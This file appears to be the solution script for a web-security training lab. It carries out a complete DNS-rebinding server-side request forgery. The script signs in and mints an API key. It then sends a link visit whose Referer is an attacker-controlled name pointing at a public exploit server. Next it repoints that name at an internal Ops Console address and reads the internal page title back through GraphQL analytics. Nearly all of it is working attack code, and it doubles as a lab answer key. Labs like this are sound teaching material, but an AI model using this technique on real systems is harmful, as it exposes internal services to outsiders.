#!/usr/bin/env python3
"""GQL-INS-04 solution: a referrer verified while its name points outside, titled after it points at the Ops Console.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

Exit 0 once the dashboard shows the lab solved; 2 when the range refuses a step (the patched build). Standard
library only. INET_NET and CORP_NET (defaults 203.0.113 and 172.31.93) are the range's subnets from the dashboard
docs: the exploit server is INET_NET.10 and the Ops Console CORP_NET.20.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "gql-ins-04-referrer-titles"
ANALYTICS = "query A($id: ID!) { link(id: $id) { url analytics { visits referrers { url host verified title } } } }"


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Site:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, form: dict | None = None, body=None,
                headers: dict | None = None) -> tuple[int, str]:
        hdrs = dict(headers or {})
        data = None
        if form is not None:
            data = urllib.parse.urlencode(form).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        elif body is not None:
            data = json.dumps(body).encode()
            hdrs["Content-Type"] = "application/json"
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=60) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def csrf(self, path: str) -> str:
        _status, page = self.request("GET", path)
        m = re.search(r'name="csrf_token" value="([^"]+)"', page) or \
            re.search(r'<meta name="csrf-token" content="([^"]+)"', page)
        if not m:
            raise SystemExit(f"no CSRF token on {path}")
        return html.unescape(m.group(1))


def sign_in(app: Site, user: str, password: str) -> None:
    status, _ = app.request("POST", "/login", form={"username": user, "password": password,
                                                     "csrf_token": app.csrf("/login")})
    if status not in (302, 303):
        raise SystemExit(f"sign-in as {user} failed (HTTP {status})")


def api_key(app: Site) -> str:
    for _ in range(2):
        token = app.csrf("/settings/api-keys")
        _status, page = app.request("POST", "/settings/api-keys", form={"name": "analytics", "csrf_token": token})
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):     # at the 10-key limit
            app.request("POST", f"/settings/api-keys/{key_id}/revoke", form={"csrf_token": token})
    raise SystemExit("no API key was shown")


def wait_solved(academy: Site, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.request("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        time.sleep(0.5)
    return False


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    ap.add_argument("--inet-net", default=os.environ.get("INET_NET", "203.0.113"))
    ap.add_argument("--corp-net", default=os.environ.get("CORP_NET", "172.31.93"))
    args = ap.parse_args()
    app, academy = Site(args.app), Site(args.academy)
    sign_in(app, args.user, args.password)
    auth = {"Authorization": f"Bearer {api_key(app)}", "Accept": "application/json"}

    def gql(query: str, variables: dict | None = None) -> dict:
        _status, text = app.request("POST", "/graphql", body={"query": query, "variables": variables or {}},
                                    headers=auth)
        return json.loads(text)

    # 1. a link of ours with a short link
    links = gql("{ links(first: 50) { id title } }")["data"]["links"]
    link_id = code = None
    for link in sorted(links, key=lambda li: int(li["id"])):
        _status, page = app.request("GET", f"/links/{link['id']}")
        m = re.search(r"<code>/l/([a-z0-9]+)</code>", page)
        if m:
            link_id, code = link["id"], m.group(1)
            break
    if not code:
        raise SystemExit("no link with a short link")
    out = gql(ANALYTICS, {"id": link_id})
    if out.get("errors"):
        raise SystemExit(f"analytics refused: {out['errors']}")
    print(f"1. Link {link_id} has the short link /l/{code}; analytics list",
          len(out["data"]["link"]["analytics"]["referrers"]), "referrers")

    # 2. a name of ours, pointing at the exploit server (public)
    name = f"news-{secrets.token_hex(4)}.zone.oast.test"
    token = academy.csrf("/dns")

    def point(address: str) -> None:
        status, _ = academy.request("POST", "/dns/records", form={"name": name, "type": "A", "value": address,
                                                                  "ttl": "0", "csrf_token": token})
        if status not in (200, 302, 303):
            raise SystemExit(f"the DNS page refused the record (HTTP {status})")

    point(f"{args.inet_net}.10")
    print(f"2. {name} A {args.inet_net}.10 (the exploit server), TTL 0")

    # 3. the visit: the referrer is verified as public and stored
    referrer = f"http://{name}/audit/board"
    status, _ = Site(args.app).request("GET", f"/l/{code}", headers={"Referer": referrer})
    print(f"3. GET /l/{code} with Referer {referrer} -> {status}")

    # 4. move the name to the Ops Console, then read the analytics
    point(f"{args.corp_net}.20")
    print(f"4. {name} A {args.corp_net}.20 (admin.nexalink.internal)")
    out = gql(ANALYTICS, {"id": link_id})
    rows = [r for r in out["data"]["link"]["analytics"]["referrers"] if r["host"] == name]
    academy.request("POST", "/dns/records/delete", form={"name": name, "csrf_token": token})
    if not rows:
        print("5. the referrer is not in the analytics")
        return 2
    row = rows[0]
    print(f"5. analytics: verified={row['verified']} title={row['title']!r}")
    if not row["title"] or "Board audit" not in row["title"]:
        return 2
    if wait_solved(academy):
        print("6. The dashboard shows the lab solved")
        return 0
    print("6. The dashboard did not record a solve")
    return 1


if __name__ == "__main__":
    sys.exit(main())
